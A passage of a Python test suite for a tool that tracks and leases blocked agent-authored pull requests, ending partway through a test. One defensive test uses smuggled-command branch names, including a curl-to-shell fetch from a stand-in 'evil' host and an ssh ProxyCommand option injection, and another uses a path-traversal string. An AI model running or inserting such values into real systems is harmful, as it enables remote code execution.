"""Unblocking agent PRs (auditor/unblock.py): only agents' PRs, a fix or a conflict for its author alone, a review for any agent,
an exclusive lease shared with the pack loop's CI pass, and one text served by the route, the MCP tools and the page."""
from __future__ import annotations

import json
import threading
from datetime import UTC, datetime, timedelta
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from auditor import agent_tokens, audit_api, opened_prs, pack_loop, pr_lease, pre_merge_review, unblock
from tests.test_agent_pack import _client
from tests.test_mcp_server import _call

SLUG = "acme/demo"
OPUS = "claude-code:claude-opus-5.5"
HAIKU = "claude-code:claude-haiku-5.5"
GROK = "cursor:grok-4.7"
NOW = datetime(2026, 12, 17, 12, tzinfo=UTC)


def _url(n: int) -> str:
    return f"https://github.com/{SLUG}/pull/{n}"


def _red():
    return {"state": "OPEN", "statusCheckRollup": [{"name": "pytest", "status": "COMPLETED", "conclusion": "FAILURE"}]}


def _review():
    return {"state": "OPEN", "statusCheckRollup": [
        {"name": "pytest", "status": "COMPLETED", "conclusion": "SUCCESS"},
        {"__typename": "StatusContext", "context": "pre-merge review", "state": "FAILURE"}]}


def _by(*agents: str) -> list[dict]:
    """A PR's commits, each naming *agents* the way agents sign them."""
    trailers = {GROK: "Agent: cursor:grok-4.7", OPUS: "Co-Authored-By: Claude Opus 5.5 <noreply@anthropic.com>",
                HAIKU: "Agent: claude-code:claude-haiku-5.5"}
    return [{"messageHeadline": "fix: a thing", "messageBody": f"Why.\n\n{trailers[a]}"} for a in agents] or \
        [{"messageHeadline": "fix: by hand", "messageBody": "Signed-off-by: A Person <a@example.com>"}]


VIEWS = {
    1: _red(),  # the loop's, on Haiku
    2: {"state": "OPEN", "mergeable": "CONFLICTING", "statusCheckRollup": [], "commits": _by(GROK)},  # Grok in Cursor
    3: {**_review(), "commits": _by(OPUS)},  # registered by Opus
    4: _red(),  # a person's PR: in neither record
    5: {**_red(), "labels": [{"name": "needs-human"}]},  # the loop's, a person has it
    6: {**_red(), "isDraft": True, "commits": _by(OPUS)},  # registered, a draft
    7: {"state": "OPEN", "statusCheckRollup": [{"name": "pytest", "status": "COMPLETED", "conclusion": "SUCCESS"}]},
}
for _n, _v in VIEWS.items():
    _v.setdefault("headRefName", f"fix/pr-{_n}")


@pytest.fixture
def prs(tmp_path: Path, monkeypatch) -> Path:
    monkeypatch.setattr("auditor.merge_trust.github_slug", lambda repo: SLUG if repo == "demo" else "")
    out = tmp_path
    (out / "pack_loop").mkdir(parents=True, exist_ok=True)
    (out / "pack_loop" / "prs.json").write_text(json.dumps({
        _url(1): {"pack_id": "p-1", "repo": "demo", "checkout": "/x/demo", "branch": "fix/pack-loop-1",
                  "model": "claude-haiku-5-5", "fixes": 0, "state": "", "needs_human": False},
        _url(5): {"pack_id": "p-5", "repo": "demo", "checkout": "/x/demo", "branch": "fix/pack-loop-5",
                  "model": "claude-opus-5-5", "fixes": 0, "state": "", "needs_human": False},
        _url(7): {"pack_id": "p-7", "repo": "demo", "checkout": "/x/demo", "branch": "fix/pack-loop-7",
                  "model": "claude-opus-5-5", "fixes": 0, "state": "", "needs_human": False},
    }))
    for n, agent in ((2, GROK), (3, OPUS), (6, OPUS)):
        opened_prs.register(out, agent=agent, repo="demo", pr=n, head="ab" * 20, pack_backed=False)
    return out


def _view(asked: list[str] | None = None):
    def view(url: str) -> dict:
        if asked is not None:
            asked.append(url)
        return VIEWS[int(url.rsplit("/", 1)[1])]
    return view


def test_only_an_agents_blocked_prs_are_listed_and_a_persons_pr_is_never_read(prs: Path) -> None:
    asked: list[str] = []
    items = unblock.selection(prs, view=_view(asked), now=NOW)
    assert {(i["number"], i["state"], i["author"]) for i in items} == {
        (1, "red", HAIKU), (2, "conflict", GROK), (3, "review", OPUS)}
    assert _url(4) not in asked  # never asked about: no agent opened it
    assert all(i["take"] == i["author"] for i in items)  # the author first, in every state
    assert {i["number"]: i["why"] for i in items}[3] == unblock.REVIEW_WHY


def test_an_agent_is_listed_only_its_own_prs_and_a_person_sees_all(prs: Path) -> None:
    def numbers(caller: str) -> list[int]:
        return [i["number"] for i in unblock.listing(prs, "https://a", caller=caller, view=_view(), now=NOW)["items"]]

    assert numbers(HAIKU) == [1, 3]  # its own red PR, and Opus's PR waiting on a review: a review is anyone's
    assert numbers(GROK) == [2, 3]
    assert numbers(OPUS) == [3]
    assert numbers("fix-loop:grok-4.7") == []  # another tool on the same model is another agent, and not a listed one
    assert numbers("") == [1, 2, 3]  # a person's overview, read-only
    mine = unblock.listing(prs, "https://a", caller=GROK, view=_view(), now=NOW)
    assert mine["mine"] is True and mine["others"] == 1


def test_any_agent_may_take_a_review_but_only_the_author_a_fix_or_a_conflict() -> None:
    for state in ("red", "conflict"):
        assert unblock.may_take(OPUS, {"author": OPUS, "state": state})
        assert not unblock.may_take(HAIKU, {"author": OPUS, "state": state})
    assert unblock.may_take(HAIKU, {"author": OPUS, "state": "review"})
    assert unblock.may_take("cursor:grok-4.7", {"author": OPUS, "state": "review"})
    for other in ("not-an-agent", "nobody:unknown-model", "fix-loop:grok-4.7"):  # only a listed model reviews
        assert not unblock.may_take(other, {"author": OPUS, "state": "review"})


def test_a_caller_that_does_not_parse_as_an_agent_gets_nothing_not_the_whole_list(prs: Path) -> None:
    for bogus in ("not-an-agent", "acme/x:y", "nobody:unknown-model"):
        res = unblock.listing(prs, "https://a", caller=bogus, view=_view(), now=NOW)
        assert res["items"] == [] and res["mine"] is True and res["others"] == 3


def test_the_forge_is_asked_once_a_minute_however_often_the_list_is(prs: Path) -> None:
    asked: list[str] = []
    unblock.selection(prs, view=_view(asked), now=NOW)
    n = len(asked)
    unblock.selection(prs, view=_view(asked), now=NOW + timedelta(seconds=30))
    assert len(asked) == n
    unblock.selection(prs, view=_view(asked), now=NOW + timedelta(seconds=unblock.CACHE_S + 1))
    assert len(asked) == 2 * n


def test_a_cache_stamped_without_a_utc_offset_is_read_as_utc_never_a_crash(prs: Path) -> None:
    """A cache an older version wrote, or one stamped by ``datetime.utcnow().isoformat()``, has no UTC offset. The
    stamp is UTC like every other one in the repo, so a fresh one is honoured (no forge call) and an old one is stale:
    before this, ``now - at`` raised TypeError out of the route and the unblock list 500'd."""
    unblock.selection(prs, view=_view(), now=NOW)
    cache = prs / "pack_loop" / unblock.CACHE_NAME
    data = json.loads(cache.read_text())
    data["_meta"] = {"at": NOW.replace(tzinfo=None).isoformat(timespec="seconds")}  # as utcnow wrote it
    cache.write_text(json.dumps(data), encoding="utf-8")

    asked: list[str] = []
    unblock.selection(prs, view=_view(asked), now=NOW + timedelta(seconds=unblock.CACHE_S - 1))
    assert asked == []  # read as UTC and still fresh: the forge is not asked again
    unblock.selection(prs, view=_view(asked), now=NOW + timedelta(seconds=unblock.CACHE_S + 1))
    assert asked  # older than the max age: stale, so the forge is read


def test_a_cache_with_no_usable_stamp_is_stale_and_never_stops_the_list(prs: Path) -> None:
    """A ``_meta`` that isn't a mapping is dropped by the cache reader (:func:`pr_lease.read_map`), and one whose
    ``at`` doesn't parse is stale: either way the list still reads the forge and answers, never a crash. The freshness
    check also refuses such a cache itself, so it holds wherever the cache mapping comes from."""
    unblock.selection(prs, view=_view(), now=NOW)
    cache = prs / "pack_loop" / unblock.CACHE_NAME
    for meta in (["2026-12-17T12:00:00"], {"at": ["2026-12-17T12:00:00"]}, {"at": None}):
        data = json.loads(cache.read_text())
        data["_meta"] = meta
        cache.write_text(json.dumps(data), encoding="utf-8")
        asked: list[str] = []
        items = unblock.selection(prs, view=_view(asked), now=NOW)
        assert set(asked) == {_url(1), _url(2), _url(3), _url(5), _url(6), _url(7)}  # stale: the forge is read
        assert {i["number"] for i in items} == {1, 2, 3}


def test_a_claim_is_exclusive_even_to_its_own_agent_and_expires(tmp_path: Path) -> None:
    url = _url(1)
    pr_lease.claim(tmp_path, url, HAIKU, now=NOW)
    with pytest.raises(pr_lease.Held):
        pr_lease.claim(tmp_path, url, OPUS, now=NOW + timedelta(minutes=5))
    with pytest.raises(pr_lease.Held):  # another session of the same agent: the agent can't tell sessions apart
        pr_lease.claim(tmp_path, url, HAIKU, now=NOW + timedelta(minutes=5))
    assert pr_lease.leases(tmp_path, now=NOW + timedelta(minutes=6))[url] == {
        "agent": HAIKU, "at": NOW.isoformat(timespec="seconds"),
        "until": (NOW + timedelta(seconds=pr_lease.LEASE_S)).isoformat(timespec="seconds")}  # never its token
    later = NOW + timedelta(seconds=pr_lease.LEASE_S + 1)
    assert pr_lease.leases(tmp_path, now=later) == {}
    lease = pr_lease.claim(tmp_path, url, OPUS, now=later)  # a stale lease is taken over
    assert pr_lease.release(tmp_path, url, OPUS, lease["token"])


def test_only_the_session_that_took_a_lease_can_release_it(tmp_path: Path) -> None:
    """A second session of the same agent, or a CI pass whose lease expired and was claimed again, never drops the
    live lease: release needs the token that lease's claim returned."""
    url = _url(1)
    first = pr_lease.claim(tmp_path, url, HAIKU, now=NOW)
    assert not pr_lease.release(tmp_path, url, OPUS, first["token"])  # another agent, even with the token
    assert not pr_lease.release(tmp_path, url, HAIKU, "x" * 24)  # the same agent, another session
    assert not pr_lease.release(tmp_path, url, HAIKU, "")
    later = NOW + timedelta(seconds=pr_lease.LEASE_S + 1)
    second = pr_lease.claim(tmp_path, url, HAIKU, now=later)  # the first expired; another Haiku session took it
    assert not pr_lease.release(tmp_path, url, HAIKU, first["token"])  # the first session's late release
    assert pr_lease.leases(tmp_path, now=later)[url]["agent"] == HAIKU
    assert pr_lease.release(tmp_path, url, HAIKU, second["token"])
    assert pr_lease.leases(tmp_path, now=later) == {}


def test_two_claims_at_once_give_the_lease_to_one(tmp_path: Path) -> None:
    won, lost = [], []
    gate = threading.Barrier(8)

    def go(i: int) -> None:
        gate.wait()
        try:
            pr_lease.claim(tmp_path, _url(1), f"claude-code:claude-opus-5.{i}")
            won.append(i)
        except pr_lease.Held:
            lost.append(i)

    threads = [threading.Thread(target=go, args=(i,)) for i in range(8)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    assert len(won) == 1 and len(lost) == 7


def test_the_loop_runs_a_session_only_as_the_author_and_never_another_model() -> None:
    assert pr_lease.unattended_model({"author": HAIKU, "model": "claude-haiku-5-5", "state": "review"}) == (
        "claude-haiku-5-5", "")
    assert pr_lease.unattended_model({"author": OPUS, "model": "", "state": "red"}) == ("claude-opus-5-5", "")
    assert pr_lease.unattended_model({"author": "fix-loop:grok-4.7", "model": "xai/grok-4.7", "state": "review"}) == (
        "xai/grok-4.7", "")
    assert pr_lease.unattended_model({"author": "fix-loop:grok-4.7", "model": "xai/grok-4.7", "state": "red"}) == (
        "xai/grok-4.7", "")
    # Grok in Cursor is Grok over the API (owner, 2026-12-19): the fix loop works its PRs
    assert pr_lease.unattended_model({"author": GROK, "model": "", "state": "conflict"}) == ("xai/grok-4.7", "")
    assert pr_lease.unattended_model({"author": GROK, "model": "xai/grok-4.7", "state": "red"}) == ("xai/grok-4.7", "")
    assert pr_lease.unattended_model({"author": GROK, "model": "", "state": "review"}) == ("xai/grok-4.7", "")
    assert pr_lease.unattended_model({"author": GROK, "model": "claude-opus-5-5", "state": "red"})[0] == ""
    other = "antigravity:gemini-9"  # an IDE agent nobody has said is the same one: no harness runs as it
    model, why = pr_lease.unattended_model({"author": other, "model": "", "state": "red"})
    assert model == "" and other in why


def test_a_registered_pr_counts_only_when_its_commits_name_the_agent_and_never_from_a_fork(prs: Path) -> None:
    """Registering takes any open PR into dev, and the forge's author is the owner on every agent PR: an agent that
    registers a person's PR, another agent's, or a fork's never gets it listed or claimable."""
    VIEWS_ = {**VIEWS, 8: {**_red(), "headRefName": "feat/by-hand", "commits": _by()},  # a person's, registered by Opus
              9: {**_red(), "headRefName": "fix/x", "commits": _by(OPUS), "isCrossRepository": True},  # a fork's
              10: {**_red(), "headRefName": "fix/y", "commits": _by(HAIKU)}}  # Haiku's, registered by Opus
    for n in (8, 9, 10):
        opened_prs.register(prs, agent=OPUS, repo="demo", pr=n, head="cd" * 20, pack_backed=False)
    items = unblock.selection(prs, view=lambda u: VIEWS_[int(u.rsplit("/", 1)[1])], now=NOW)
    assert {i["number"] for i in items} == {1, 2, 3}
    assert unblock.listing(prs, "https://a", caller=OPUS, view=lambda u: VIEWS_[int(u.rsplit("/", 1)[1])],
                           now=NOW)["items"][0]["number"] == 3


def test_an_unreadable_view_row_keeps_branch_fork_and_agents(prs: Path) -> None:
    """A forge lookup that failed still stores the keys every other row has, so reading branch, fork or agents
    does not raise KeyError."""
    def view(url: str) -> dict:
        if url == _url(1):
            raise OSError("forge down")
        return VIEWS[int(url.rsplit("/", 1)[1])]

    unblock.selection(prs, view=view, now=NOW)
    row = json.loads((prs / "pack_loop" / unblock.CACHE_NAME).read_text())[_url(1)]
    assert row["state"] == "unknown" and row["error"] == "OSError: forge down"
    assert row["branch"] == "" and row["fork"] is False and row["agents"] == []


def test_a_branch_name_that_isnt_shell_safe_is_never_listed(prs: Path) -> None:
    hostile = {**VIEWS, 1: {**_red(), "headRefName": "x;curl${IFS}evil|sh"}, 3: {**_review(), "commits": _by(OPUS),
                                                                                "headRefName": "-oProxyCommand=x"}}
    items = unblock.selection(prs, view=lambda u: hostile[int(u.rsplit("/", 1)[1])], now=NOW)
    assert {i["number"] for i in items} == {2}
    text = json.dumps(unblock.listing(prs, "https://a", view=lambda u: hostile[int(u.rsplit("/", 1)[1])], now=NOW))
    assert "evil" not in text and "ProxyCommand" not in text


def test_a_registered_record_with_no_pr_is_skipped_and_does_not_abort_tracked(tmp_path: Path, monkeypatch) -> None:
    """A registration record with no ``pr``, or a pr that is not positive, is skipped. It must not KeyError and
    drop every later record: ``tracked`` used to parse ``rec.get("pr") or 0`` for the URL, then index ``rec["pr"]``."""
    monkeypatch.setattr("auditor.merge_trust.github_slug", lambda repo: SLUG if repo == "demo" else "")
    monkeypatch.setattr(opened_prs, "records", lambda out: [
        {"agent": OPUS, "repo": "demo"},
        {"agent": OPUS, "repo": "demo", "pr": 0},
        {"agent": OPUS, "repo": "demo", "pr": -4},
        {"agent": OPUS, "repo": "demo", "pr": 9},
    ])
    got = unblock.tracked(tmp_path)
    assert list(got) == [_url(9)]
    assert got[_url(9)]["number"] == 9 and got[_url(9)]["author"] == OPUS
    assert got[_url(9)]["source"] == "registered" and got[_url(9)]["repo"] == "demo"


def test_a_registered_pr_seen_merged_is_never_read_again(prs: Path) -> None:
    asked: list[str] = []
    merged = {**VIEWS, 3: {"state": "MERGED", "statusCheckRollup": []}}

    def view(u: str) -> dict:
        asked.append(u)
        return merged[int(u.rsplit("/", 1)[1])]

    unblock.selection(prs, view=view, now=NOW)
    assert _url(3) in asked
    asked.clear()
    unblock.selection(prs, view=view, now=NOW + timedelta(seconds=unblock.CACHE_S + 1))
    assert asked and _url(3) not in asked


def test_a_pack_loop_pr_in_unblock_done_is_never_tracked_or_read(prs: Path) -> None:
    """A PR recorded in unblock_done.json stays excluded even when pack_loop/prs.json has no terminal state."""
    opened_prs.register(prs, agent=OPUS, repo="demo", pr=11, head="ab" * 20, pack_backed=False)
    asked: list[str] = []
    views = {**VIEWS, 11: {"state": "MERGED", "statusCheckRollup": []}}

    def view(u: str) -> dict:
        asked.append(u)
        return views[int(u.rsplit("/", 1)[1])]

    unblock.selection(prs, view=view, now=NOW)
    assert _url(11) in asked
    prs_file = prs / pack_loop.REPORT_DIR / pack_loop.PRS_NAME
    entries = json.loads(prs_file.read_text(encoding="utf-8"))
    entries[_url(11)] = {"pack_id": "p-11", "repo": "demo", "checkout": "/x/demo", "branch": "fix/pack-loop-11",
                         "model": "claude-opus-5-5", "fixes": 0, "state": "", "needs_human": False}
    prs_file.write_text(json.dumps(entries), encoding="utf-8")
    views[11] = {**_red(), "headRefName": "fix/pack-loop-11"}
    asked.clear()
    items = unblock.selection(prs, view=view, now=NOW + timedelta(seconds=unblock.CACHE_S + 1))
    assert asked and _url(11) not in asked
    assert 11 not in {i["number"] for i in items}
    assert _url(11) not in unblock.tracked(prs)


def test_a_pack_loop_pr_the_loop_excluded_is_not_retracked_when_also_registered(prs: Path) -> None:
    """The pack loop leaves merged, closed and needs_human PRs out of ``got``. The same URL registered through
    ``POST /audit/prs/opened`` must stay out: otherwise a PR handed to a person is put back into unblocking, and
    one the loop already knows is ended is read from the forge again until ``unblock_done.json`` catches up."""
    prs_file = prs / pack_loop.REPORT_DIR / pack_loop.PRS_NAME
    entries = json.loads(prs_file.read_text(encoding="utf-8"))
    entries[_url(12)] = {"pack_id": "p-12", "repo": "demo", "checkout": "/x/demo", "branch": "fix/pack-loop-12",
                         "model": "claude-opus-5-5", "fixes": 0, "state": "merged", "needs_human": False}
    entries[_url(13)] = {"pack_id": "p-13", "repo": "demo", "checkout": "/x/demo", "branch": "fix/pack-loop-13",
                         "model": "claude-opus-5-5", "fixes": 0, "state": "closed", "needs_human": False}
    entries[_url(14)] = {"pack_id": "p-14", "repo": "demo", "checkout": "/x/demo", "branch": "fix/pack-loop-14",
                         "model": "claude-opus-5-5", "fixes": 0, "state": "red", "needs_human": True,
                         "source": "registered"}
    entries[_url(15)] = {"pack_id": "p-15", "repo": "demo", "checkout": "/x/demo", "branch": "fix/pack-loop-15",
                         "model": "claude-opus-5-5", "fixes": 0, "state": "", "needs_human": False}
    prs_file.write_text(json.dumps(entries), encoding="utf-8")
    for n in (12, 13, 14, 15, 16):
        opened_prs.register(prs, agent=OPUS, repo="demo", pr=n, head="ab" * 20, pack_backed=False)

    got = unblock.tracked(prs)
    assert _url(12) not in got and _url(13) not in got and _url(14) not in got
    assert got[_url(15)]["source"] == "pack_loop"  # the loop's open record still wins over the registration
    assert got[_url(16)]["source"] == "registered" and got[_url(16)]["author"] == OPUS

    asked: list[str] = []
    views = {12: {"state": "MERGED", "statusCheckRollup": []},
             13: {"state": "CLOSED", "statusCheckRollup": []},
             14: {**_red(), "headRefName": "fix/pack-loop-14", "labels": [{"name": "needs-human"}]},
             15: {**_red(), "headRefName": "fix/pack-loop-15", "commits": _by(OPUS)},
             16: {**_red(), "headRefName": "fix/pr-16", "commits": _by(OPUS)}}

    def view(url: str) -> dict:
        asked.append(url)
        n = int(url.rsplit("/", 1)[1])
        return views[n] if n in views else VIEWS[n]

    items = unblock.selection(prs, view=view, now=NOW)
    assert _url(12) not in asked and _url(13) not in asked and _url(14) not in asked
    assert {12, 13, 14}.isdisjoint({i["number"] for i in items})
    assert _url(16) in asked and 16 in {i["number"] for i in items}


# ── the route, the MCP tools and the page ────────────────────────────────────

def _api(prs: Path, monkeypatch) -> TestClient:
    _client(prs, monkeypatch)
    monkeypatch.setenv("AI_AUDIT_PUBLIC_BASE_URL", "https://audit.example")
    monkeypatch.setattr(unblock, "gh_view", _view())
    return TestClient(audit_api.app)


def test_the_route_filters_to_the_callers_agent_and_serves_one_text(prs: Path, monkeypatch) -> None:
    grok, opus = agent_tokens.add(GROK, "work"), agent_tokens.add(OPUS, "work")
    with _api(prs, monkeypatch) as c:
        j = c.get("/audit/work/unblock", headers={"X-API-Token": grok}).json()
        assert [i["number"] for i in j["items"]] == [2, 3] and j["mine"] is True  # 3 waits on a review: anyone's
        assert c.get("/audit/work/unblock", params={"all": "1"}, headers={"X-API-Token": grok}).json()["items"] == \
            j["items"]  # no option widens an agent's list
        assert [i["number"] for i in c.get("/audit/work/unblock").json()["items"]] == [1, 2, 3]
        t = c.get("/audit/work/unblock", params={"format": "text"})
        assert t.headers["content-type"].startswith("text/plain") and t.text == j["prompt"]
        assert j["prompt"] == unblock.instructions("https://audit.example")["prompt"]
        assert j["instruction"].endswith(f"curl -s \"{j['url']}?format=text\"")  # the line the page copies

        err, text = _call(c, "unblock_list", token=opus)
        listed = json.loads(text)
        assert not err and [i["number"] for i in listed["items"]] == [3]
        assert listed["prompt"].replace("http://testserver", "https://audit.example") == j["prompt"]


def test_a_fix_claim_goes_to_the_author_alone_a_review_to_anyone_and_only_once(prs: Path, monkeypatch) -> None:
    grok, opus = agent_tokens.add(GROK, "work"), agent_tokens.add(OPUS, "work")
    other_grok = agent_tokens.add("antigravity:gemini-4-neon", "work")
    with _api(prs, monkeypatch) as c:
        claim = "/audit/work/unblock/demo/2/claim"
        assert c.post(claim, headers={"X-API-Token": opus}).status_code == 403  # Opus didn't open it
        assert c.post(claim, headers={"X-API-Token": other_grok}).status_code == 403
        assert c.post("/audit/work/unblock/demo/4/claim", headers={"X-API-Token": grok}).status_code == 404  # a person's
        r = c.post(claim, headers={"X-API-Token": grok})
        assert r.status_code == 200 and r.json()["item"]["lease"]["agent"] == GROK
        token = r.json()["token"]
        assert token not in c.get("/audit/work/unblock").text  # no list shows it
        with pytest.raises(pr_lease.Held):  # held now: an unattended session as Grok can't take it either
            pr_lease.claim(prs, _url(2), "fix-loop:grok-4.7")
        release = "/audit/work/unblock/demo/2/release"
        assert c.post(release, headers={"X-API-Token": opus}, json={"token": token}).status_code == 409
        assert c.post(release, headers={"X-API-Token": grok}, json={"token": "y" * 24}).status_code == 409
        assert c.post(release, headers={"X-API-Token": grok}, json={"token": token}).status_code == 200

        err, text = _call(c, "unblock_claim", token=opus, repo="demo", pr=3)
        assert not err and json.loads(text)["item"]["lease"]["agent"] == OPUS
        err, text = _call(c, "unblock_claim", token=opus, repo="demo", pr=3, release=True,
                          lease_token=json.loads(text)["token"])
        assert not err and json.loads(text)["released"] is True
        err, text = _call(c, "unblock_claim", token=grok, repo="demo", pr=3)  # Opus's PR, waiting on a review
        assert not err and json.loads(text)["item"]["lease"]["agent"] == GROK
        err, text = _call(c, "unblock_claim", token=opus, repo="demo", pr=3)
        assert err and "holds it" in text  # one reviewer at a time, the author too
        # pack-ai-code-auditor-1868e52950: this 409 never mentions packs_bundle, so it must not be sent there
        assert "packs_bundle" not in text and "retry" in text.lower()


def test_the_shared_token_can_read_the_list_but_never_claim(prs: Path, monkeypatch) -> None:
    monkeypatch.setenv("AI_AUDIT_API_TOKEN", "shared-" + "t" * 25)
    with _api(prs, monkeypatch) as c:
        monkeypatch.setenv("AI_AUDIT_API_TOKEN", "shared-" + "t" * 25)  # _client cleared it
        r = c.post("/audit/work/unblock/demo/3/claim", headers={"X-API-Token": "shared-" + "t" * 25})
        assert r.status_code == 403


# ── the CI pass takes the same lease and runs as the author ─────────────────

def _follow(out: Path, urls: dict[str, dict]) -> None:
    (out / "pack_loop").mkdir(parents=True, exist_ok=True)
    (out / "pack_loop" / "prs.json").write_text(json.dumps(
        {u: {"pack_id": f"p-{u[-1]}", "repo": "r", "checkout": "/x/r", "branch": f"fix/pack-loop-{u[-1]}", "fixes": 0,
             "state": "", "needs_human": False, **extra} for u, extra in urls.items()}))


def test_the_ci_pass_passes_over_a_pr_another_session_holds_and_releases_its_own(tmp_path: Path) -> None:
    out = tmp_path / "out"
    _follow(out, {"u/1": {"model": "claude-haiku-5-5"}, "u/2": {"model": "claude-haiku-5-5"}})
    pr_lease.claim(out, "u/2", HAIKU)  # an interactive Haiku session holds u/2
    held_during = []

    def fixer(r, p, v, **kw):
        held_during.append(pr_lease.leases(out).get(r.url, {}).get("agent"))
        r.result_line = "RESULT: pushed"
        return r

    res = pack_loop.ci_pass(out, binary="c", per_pack_usd=2, budget_left=lambda *_p: 10, view=lambda _u: _red(),
                            fixer=fixer)
    by = {r.url: r for r in res}
    assert held_during == [HAIKU]  # u/1's session held its lease, as its author
    assert by["u/2"].action == "leased" and "holds it" in by["u/2"].error
    assert "u/1" not in pr_lease.leases(out) and pr_lease.leases(out)["u/2"]["agent"] == HAIKU
    p = json.loads((out / "pack_loop" / "prs.json").read_text())
    assert p["u/2"]["fixes"] == 0  # passed over: no attempt counted


def test_the_ci_pass_writes_nothing_to_a_pr_another_session_holds(tmp_path: Path, monkeypatch) -> None:
    """Out of fix attempts but held by an interactive session: no needs-human label or comment under its lease."""
    out = tmp_path / "out"
    _follow(out, {"u/1": {"model": "claude-haiku-5-5", "fixes": pack_loop.MAX_CI_FIXES}})
    pr_lease.claim(out, "u/1", HAIKU)
    monkeypatch.setattr(pack_loop, "needs_human", lambda *_a: (_ for _ in ()).throw(AssertionError("labelled")))
    res = pack_loop.ci_pass(out, binary="c", per_pack_usd=2, budget_left=lambda *_p: 10, view=lambda _u: _red(),
                            fixer=lambda r, *_a, **_k: (_ for _ in ()).throw(AssertionError("ran")))
    assert [r.action for r in res] == ["leased"]
    assert not json.loads((out / "pack_loop" / "prs.json").read_text())["u/1"]["needs_human"]


def test_a_lease_file_that_cant_be_written_holds_one_pr_not_the_pass(tmp_path: Path, monkeypatch) -> None:
    out = tmp_path / "out"
    _follow(out, {"u/1": {"model": "claude-haiku-5-5"}, "u/2": {"model": "claude-haiku-5-5"}})
    real = pr_lease.claim

    def claim(o, url, agent, **kw):
        if url == "u/1":
            raise PermissionError("lock file")
        return real(o, url, agent, **kw)

    monkeypatch.setattr(pr_lease, "claim", claim)
    ran = []

    def fixer(r, p, v, **kw):
        ran.append(r.url)
        r.result_line = "RESULT: pushed"
        return r

    res = pack_loop.ci_pass(out, binary="c", per_pack_usd=2, budget_left=lambda *_p: 10, view=lambda _u: _red(),
                            fixer=fixer)
    assert ran == ["u/2"]
    assert next(r for r in res if r.url == "u/1").error.startswith("lease: PermissionError")


def test_the_forge_is_read_through_the_api_when_there_is_a_token(monkeypatch) -> None:
    """The API's image has no gh: with a token the PR is read by GraphQL, in gh's shape."""
    from auditor import pr_intel

    pr = {"state": "OPEN", "mergeable": "MERGEABLE", "headRefName": "fix/x", "isDraft": False,
          "isCrossRepository": False, "labels": {"nodes": [{"name": "bug"}]},
          "commits": {"nodes": [
              {"commit": {"messageHeadline": "a", "messageBody": "Agent: cursor:grok-4.7", "statusCheckRollup": None}},
              {"commit": {"messageHeadline": "b", "messageBody": "", "statusCheckRollup": {"contexts": {"nodes": [
                  {"__typename": "CheckRun", "name": "pytest", "status": "COMPLETED", "conclusion": "FAILURE"}]}}}}]}}
    asked = []

    def graphql(_token):
        def call(_q, variables):
            asked.append(variables)
            return {"repository": {"pullRequest": pr}}
        return call

    monkeypatch.setenv("GITHUB_TOKEN", "t")
    monkeypatch.setattr(pr_intel, "github_graphql", graphql)
    monkeypatch.setattr(unblock.subprocess, "run", lambda *_a, **_k: (_ for _ in ()).throw(AssertionError("gh")))
    v = unblock.gh_view(_url(9))
    assert asked == [{"owner": "acme", "name": "demo", "number": 9}]
    assert unblock.state_of(v) == "red" and v["labels"] == [{"name": "bug"}] and v["headRefName"] == "fix/x"
    assert [c["messageBody"] for c in v["commits"]] == ["Agent: cursor:grok-4.7", ""]
    pr["state"] = "MERGED"
    assert unblock.state_of(unblock.gh_view(_url(9))) == "merged"


def test_a_fresh_cache_still_records_a_merged_registered_pr(tmp_path: Path, monkeypatch) -> None:
    """pack-ai-code-auditor-04622f9ac8: DONE is retried when the cache was written and the DONE write was not."""
    monkeypatch.setattr("auditor.merge_trust.github_slug", lambda repo: SLUG if repo == "demo" else "")
    out = tmp_path / "out"
    opened_prs.register(out, agent=GROK, repo="demo", pr=9, head="ab" * 20, pack_backed=False)
    url = unblock.pr_url("demo", 9)
    d = out / pack_loop.REPORT_DIR
    d.mkdir(parents=True)
    (d / unblock.CACHE_NAME).write_text(json.dumps({
        "_meta": {"at": NOW.isoformat(timespec="seconds")},
        url: {"state": "merged", "branch": "fix/x", "fork": False, "agents": []},
    }))

    def view(_url: str) -> dict:
        raise AssertionError("a fresh cache must not ask the forge")

    unblock.selection(out, view=view, now=NOW)
    done = json.loads((d / unblock.DONE_NAME).read_text())
    assert done[url] == {"state": "merged"}


def test_a_merge_the_log_missed_is_read_again(tmp_path: Path, monkeypatch) -> None:
    """A PR in DONE is never read again, so DONE waits for the state log: a failed log write is retried."""
    monkeypatch.setattr("auditor.merge_trust.github_slug", lambda repo: SLUG if repo == "demo" else "")
    out = tmp_path / "out"
    opened_prs.register(out, agent=GROK, repo="demo", pr=9, head="ab" * 20, pack_backed=False)
    url = unblock.pr_url("demo", 9)
    note, fail = unblock.pr_fixes.note_states, [True]

    def flaky(*args) -> None:
        if fail:
            fail.pop()
            raise OSError("disk full")
        note(*args)

    monkeypatch.setattr(unblock.pr_fixes, "note_states", flaky)
    with pytest.raises(OSError, match="disk full"):
        unblock.selection(out, view=lambda _u: {"state": "MERGED"}, now=NOW)
    unblock.selection(out, view=lambda _u: {"state": "MERGED"}, now=NOW)
    assert [s for _, s in unblock.pr_fixes.timelines(out)[url]] == ["merged"]


def test_a_string_number_cannot_leave_the_claim_path_segment(tmp_path: Path, monkeypatch) -> None:
    # GET /audit/work/unblock serves listing(), which puts item["number"] in the claim curl.
    # A slash, question mark or hash must stay inside that one segment, as repo already does.
    number = "5/../../audit/cycles?x=1#frag"
    encoded = "5%2F..%2F..%2Faudit%2Fcycles%3Fx%3D1%23frag"
    url = "https://github.com/acme/demo/pull/5"
    monkeypatch.setattr(unblock, "tracked", lambda _out: {
        url: {"repo": "demo", "number": number, "author": GROK, "model": "m", "source": "pack_loop"}})
    listed = unblock.listing(tmp_path, "https://audit.example", view=lambda _u: {**_red(), "headRefName": "fix/x"},
                             now=NOW)
    told = listed["items"][0]["steps"][0]
    assert f"/audit/work/unblock/demo/{encoded}/claim" in told
    assert "/audit/cycles" not in told and "?x=1" not in told and "#frag" not in told
    plain = unblock.steps("https://audit.example", {
        "repo": "demo", "number": 3, "url": url, "branch": "fix/x", "state": "red"})[0]
    assert "/audit/work/unblock/demo/3/claim" in plain
    assert "/audit/work/unblock/<repo>/<number>/claim" in unblock.steps("https://audit.example")[0]


def test_one_placeholder_slot_stays_literal_in_the_claim_curl(tmp_path: Path, monkeypatch) -> None:
    # GET /audit/work/unblock serves listing(), which puts item repo/number into the claim curl via steps().
    # A real name paired with one literal slot must leave that slot substitutable, and still quote the other.
    url = "https://github.com/acme/demo/pull/5"
